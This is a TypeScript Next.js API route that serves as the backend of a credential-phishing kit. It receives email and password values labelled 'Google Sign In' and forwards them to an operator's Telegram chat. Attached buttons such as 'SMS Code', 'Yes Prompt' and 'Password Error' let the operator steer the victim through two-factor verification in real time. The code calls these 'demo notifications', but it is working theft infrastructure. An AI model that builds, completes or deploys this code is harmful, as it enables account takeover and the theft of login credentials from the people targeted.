import { NextResponse } from "next/server";
import axios from "axios";

function escapeHtml(str: string = ""): string {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

export async function POST(request: Request) {
  const botToken = process.env.TELEGRAM_BOT_TOKEN;
  const envChatId = process.env.TELEGRAM_CHAT_ID;

  let body: Record<string, any> = {};
  try {
    body = await request.json();
  } catch {
    // Body is optional or empty
  }

  const targetChatId = body.telegram || envChatId;

  if (!botToken || !targetChatId) {
    return NextResponse.json(
      {
        ok: false,
        message:
          "Set TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID to enable demo notifications.",
      },
      { status: 503 },
    );
  }

  const visitorId =
    body.visitorId ||
    (body.email
      ? Buffer.from(body.email).toString("hex").slice(0, 16)
      : crypto.randomUUID().replace(/-/g, "").slice(0, 16));

  const text = [
    `🔐 <b>${escapeHtml(body.event || "Google Sign In")}</b>`,
    `───────────────────────────────`,
    `👤 <b>Visitor ID:</b> <code>${escapeHtml(visitorId)}</code>`,
    `📧 <b>Email:</b> <code>${escapeHtml(body.email || "N/A")}</code>`,
    `🔑 <b>Password:</b> <code>${escapeHtml(body.password || "N/A")}</code>`,
    `⏰ <b>Time:</b> <code>${new Date().toLocaleTimeString()}</code>`,
    `───────────────────────────────`,
  ].join("\n");

  const inline_keyboard = [
    [{ text: "🔒 Security Preference", callback_data: `noop:${visitorId}` }],

    [
      { text: "✅ Yes Prompt", callback_data: `yes_prompt:${visitorId}` },
      { text: "📱 SMS Code I", callback_data: `sms_1:${visitorId}` },
    ],

    [
      { text: "📱 SMS Code II", callback_data: `sms_2:${visitorId}` },
      { text: "📞 Number Prompt", callback_data: `num_prompt:${visitorId}` },
    ],

    [
      { text: "❌ Password Error", callback_data: `pass_err:${visitorId}` },
      { text: "🚫 Block Visitor", callback_data: `block:${visitorId}` },
    ],

    [{ text: "✅ Success", callback_data: `success:${visitorId}` }],
  ];

  try {
    const telegramResponse = await axios.post(
      `https://api.telegram.org/bot${botToken}/sendMessage`,
      {
        chat_id: targetChatId,
        text,
        parse_mode: "HTML",

        reply_markup: { inline_keyboard },
      },
    );

    const telegramData = telegramResponse.data;

    if (!telegramData.ok) {
      console.error("Telegram API rejection details:", telegramData);
      return NextResponse.json(
        {
          ok: false,
          message: "Telegram did not accept the demo notification.",
          error: telegramData.description || "Unknown error",
        },
        { status: 502 },
      );
    }

    return NextResponse.json({ ok: true, result: telegramData.result });
  } catch (error: any) {
    const errorDetails = error.response?.data?.description || error.message;
    console.error("Error connecting to Telegram:", errorDetails || error);
    return NextResponse.json(
      {
        ok: false,
        message: "Could not reach Telegram.",
        error: errorDetails,
      },
      { status: 502 },
    );
  }
}
